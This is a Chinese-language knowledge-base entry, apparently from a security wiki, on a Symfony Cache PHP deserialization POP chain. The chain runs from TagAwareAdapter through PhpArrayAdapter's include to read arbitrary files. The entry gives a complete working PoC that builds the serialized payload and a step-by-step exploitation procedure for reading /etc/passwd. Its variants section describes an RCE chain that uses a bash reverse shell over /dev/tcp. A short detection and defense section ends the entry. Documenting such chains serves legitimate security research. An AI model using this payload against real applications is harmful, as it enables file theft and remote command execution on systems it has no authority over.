---
id: web-php-deserialization-symfony-cache-tagawareadapter-phparrayadapter-include
title: Symfony Cache 反序列化 POP 链（任意文件读变体）：TagAwareAdapter::__destruct → invalidateTags → pool->saveDeferred → PhpArrayAdapter::initialize 的 include 可控 file 读取文件
type: scenario
domain: web
path: web/php/deserialization
technique: symfony-cache-tagawareadapter-phparrayadapter-include-read
tags:
- php
- symfony
- deserialization
- pop-chain
- cache
- phparrayadapter
- tagawareadapter
- file-read
- include
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1292
  verified_at: '2026-12-15T06:15:35+08:00'
  notes: 已对照原文代码与 5 张截图核对：TagAwareAdapter::__destruct→invalidateTags→PhpArrayAdapter::saveDeferred→initialize→include file 链与 Payload 一致，/etc/passwd 回显实证；与既有 ProxyAdapter→system RCE 卡前半链相同但 sink/危害不同，dedup_review 理由成立，保留；未在本地复现。
url: /docs/web/php/deserialization/web-php-deserialization-symfony-cache-tagawareadapter-phparrayadapter-include/
draft: false
kb_aliases:
- TagAwareAdapter 文件读取
- PhpArrayAdapter include
- Symfony Cache POP 链 文件读
- PhpArrayTrait initialize
- Laravel unserialize POP chain
- CacheItem deferred saveDeferred
---

## 一句话结论

存在任意 `unserialize()` 入口且 classpath 有 Symfony Cache 组件时，可构造 `TagAwareAdapter{deferred=[CacheItem], pool=PhpArrayAdapter{file=目标文件}}`：`__destruct()` → `commit()` → `invalidateTags()` 遍历 `deferred` 调 `$this->pool->saveDeferred($item)` → `PhpArrayAdapter::saveDeferred()` 在 `$this->values` 为 null 时 `initialize()` → `(include $this->file)` 把可控 `file` 包含，非 PHP 文本（如 `/etc/passwd`）被原样输出，实现任意文件读取/包含。

## 原理

- **入口**：`Symfony\Component\Cache\Adapter\TagAwareAdapter::__destruct()` 调 `$this->commit()`，`commit()` 调 `$this->invalidateTags([])`。
- **任意 pool 对象分发**：`invalidateTags()` 中若 `$this->deferred` 非空，执行 `foreach ($items as $key => $item) { if (!$this->pool->saveDeferred($item)) { unset(...); $ok = false; } }` —— `$this->pool` 是反序列化可控的属性，于是可对任意对象的 `saveDeferred` 发调用。
- **PhpArrayAdapter 的 include sink**：`PhpArrayAdapter::saveDeferred($item)` 先判断 `if (null === $this->values) { $this->initialize(); }`；`initialize()`（来自 `PhpArrayTrait`）中 `if (!file_exists($this->file)) {...}` 之后执行 `$values = (include $this->file) ?: [[], []];` 并把结果 `list($this->keys, $this->values) = $values;`。`$this->file` 可控，`include` 非 PHP 文件会把文件内容原样输出（文件读取），若指向可写 PHP 文件则等同代码执行。
- **可控性**：反序列化时所有 private/protected 属性均可赋任意值（`TagAwareAdapter.deferred`、`pool`、`PhpArrayAdapter.file`、`CacheItem.key/value/expiry/poolHash` 等），`(array)` 强转后 protected 键为 `\0*\0name`。
- **失败支线（原文作者尝试）**：同一 `invalidateTags` 里 `$this->pool->saveDeferred` 也可指向 `ProxyAdapter`：其 `doSave` 会 `$innerItem = $f($this->namespace.$item["\0*\0key"], null)`（`$f=$this->createCacheItem` 可设 `call_user_func`），可调 `file_get_contents($file, null)` 但无回显，作者放弃。
- **兄弟链**：`ProxyAdapter::doSave` 的 `($this->setInnerItem)($innerItem, $item)` 把 `setInnerItem='system'`、`innerItem=命令` 即 RCE（官方 exp 用 bash 反弹）。

## 触发条件

- 应用有可控 `unserialize()` 入口（如 Laravel 路由 `$request->input('payload')` 直接 `@unserialize($payload)`）。
- classpath 存在 Symfony Cache 组件（`Symfony\Component\Cache\Adapter\TagAwareAdapter`、`PhpArrayAdapter`、`CacheItem`、`PhpArrayTrait`）。
- PHP 反序列化允许还原 private/protected 属性；目标文件路径可读（`file_exists` 通过）。

## 利用步骤

1. 确认入口是可控 `unserialize()`（Laravel 路由回显 `highlight_file(__FILE__)` 时可见题面代码）。
2. 定义同名命名空间的 `CacheItem`（protected key/value/expiry/poolHash）与 `PhpArrayAdapter`（private file=目标文件）、`TagAwareAdapter`（private deferred=['flight'=>CacheItem], pool=PhpArrayAdapter）。
3. `echo urlencode(serialize(new TagAwareAdapter()));` 生成 payload，URL 提交到 `?payload=...`。
4. 反序列化结束对象销毁：`__destruct` → `commit` → `invalidateTags` → `pool->saveDeferred($item)` → `PhpArrayAdapter::saveDeferred` → `initialize()` → `include $this->file`，文件内容被输出（原文读 `/etc/passwd` 成功）。
5. 若目标文件是 PHP 会按代码执行；否则按文本回显；`count($values)` 校验不满足时后续报错不影响前面的 include 输出。

## PoC

```php
<?php
namespace Symfony\Component\Cache {
    final class CacheItem {
        protected $key = '';
        protected $value;
        protected $isHit = false;
        protected $expiry = 'sjdjfkas';
        protected $defaultLifetime;
        protected $metadata = [];
        protected $newMetadata = [];
        protected $innerItem;
        protected $poolHash = '123';
        protected $isTaggable = false;
    }
}
namespace Symfony\Component\Cache\Adapter {
    use Symfony\Component\Cache\CacheItem;
    class PhpArrayAdapter {
        private $file;
        public function __construct() { $this->file = '/etc/passwd'; }
    }
    class TagAwareAdapter {
        private $deferred = [];
        private $pool;
        public function __construct() {
            $this->deferred = array('flight' => new CacheItem());
            $this->pool = new PhpArrayAdapter();
        }
    }
}
namespace {
    echo urlencode(serialize(new Symfony\Component\Cache\Adapter\TagAwareAdapter()));
}
```

## 变体与关联

- **RCE 版（官方 exp）**：同入口改 `pool=ProxyAdapter`，`setInnerItem='system'`、`CacheItem.innerItem='bash -i >& /dev/tcp/.../9998 0>&1'`、双方 `poolHash` 相同 → `doSave` 的 `($this->setInnerItem)($innerItem, $item)` 执行命令。
- **Doctrine RCE1**：`CacheAdapter::__destruct → delete → PhpArrayAdapter::initialize` 的 include 链（同时写文件）。
- 关联：[[web-php-deserialization-symfony-cache-tagawareadapter-proxyadapter-dosave-system]]、[[web-php-deserialization-doctrine-rce1-cacheadapter-filewrite-phparrayadapter-include]]。
- 边界：无 `unserialize()` 入口、无 symfony/cache 组件、Symfony 新版本改属性/构造结构时失效。

## 检测与防御

- 检测：反序列化数据含 `TagAwareAdapter`/`PhpArrayAdapter`/`CacheItem` 类名与 `\0*\0file` 等键；请求参数含 `%00` 转义的序列化串；PHP 日志中 include 任意路径。
- 防御：禁止用户可控 `unserialize()`（改 JSON）；用 `allowed_classes` 白名单；升级 Symfony；`include` 路径不可控。
